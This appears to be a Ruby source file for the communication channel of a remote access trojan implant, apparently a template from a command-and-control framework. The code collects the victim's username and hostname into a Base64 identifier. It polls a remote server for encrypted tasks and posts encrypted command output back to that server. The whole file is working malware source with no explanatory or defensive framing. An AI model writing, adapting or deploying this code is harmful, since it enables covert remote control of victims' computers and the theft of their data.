class Channel
  require 'net/http'
  require 'socket'
  def initialize()
    @server = envkey()
    @crypto = Crypto.new
    imp_id = '{{IMP_ID}}'
    user = ENV["USER"]
    comp = Socket.gethostname
    dom = Socket.gethostname
    rand = (0...5).map{(97+ rand(26)).chr}.join
    @rat_id = Base64.encode64("#{rand}:#{imp_id}:#{user}:#{comp}:#{dom}")
  end
  def get_task()
    get_task = URI("#{@server}/?id=#{@rat_id}")
    enc_task = Net::HTTP.get_response(get_task)
    @crypto.dec(enc_task.body)
  end
  def task_io(data)
    enc_output = @crypto.enc(data)
    post_output = URI("#{@server}/")
    post_response = Net::HTTP.post(post_output, enc_output)
    post_response.body
  end
end
